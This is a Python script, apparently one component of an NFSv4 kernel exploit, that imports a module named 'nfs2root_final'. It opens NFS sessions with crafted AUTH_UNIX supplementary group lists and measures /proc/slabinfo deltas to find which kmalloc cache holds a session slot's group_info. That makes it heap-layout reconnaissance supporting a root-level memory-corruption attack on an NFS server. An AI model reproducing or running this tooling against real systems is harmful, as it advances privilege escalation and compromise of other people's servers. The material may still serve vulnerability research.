#!/usr/bin/env python3
"""probe_cache.py -- which kmalloc cache does the slot cred's group_info use?

Reads /proc/slabinfo active_objs for a few caches before/after one AUTH_UNIX
SEQUENCE with N supplementary gids and prints the deltas.  group_info(N) is
8+4N bytes; the slot holds one reference, so the net delta shows the class.

usage: sudo python3 probe_cache.py [host] [port] [ngids]
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import nfs2root_final as F                        # noqa: E402

CACHES = ("kmalloc-8", "kmalloc-16", "kmalloc-32", "kmalloc-64",
          "kmalloc-96", "kmalloc-128")


def slab():
    out = {}
    for line in open("/proc/slabinfo"):
        f = line.split()
        if f[0] in CACHES:
            out[f[0]] = int(f[1])
    return out


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    ng = int(sys.argv[3]) if len(sys.argv) > 3 else 14
    gids = [0x44556600 + k for k in range(ng)]
    nf = F.NFS(host, port)
    owner = b"cache-" + os.urandom(6).hex().encode()
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(owner) + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    nf.call(F.compound(b"", [F.create_session(clid, 1, F.CACHED, 4)]))
    r = nf.call(F.compound(b"", [F.create_session(clid, 2, F.CACHED, 4)]))
    st, ops = F.walk(r)
    sid = r[ops[0][2]:ops[0][2] + 16]
    # warm: one AUTH_UNIX request so per-request caches are steady
    F.CRED[0] = (1000, [1], b"w")
    nf.call(F.compound(b"", [F.sequence(sid, 1, 1, 0)]), F.AUTH_UNIX)
    F.CRED[0] = (0x55667788, gids, b"one")
    a = slab()
    rr = nf.call(F.compound(b"", [F.sequence(sid, 1, 1, 1)]), F.AUTH_UNIX)
    b = slab()
    F.CRED[0] = None
    st, ops = F.walk(rr)
    print("[*] ngids=%d status=%s" % (ng, st))
    for c in CACHES:
        if c in a and c in b and a[c] != b[c]:
            print("    %-12s %+d" % (c, b[c] - a[c]))
    return 0


if __name__ == "__main__":
    sys.exit(main())
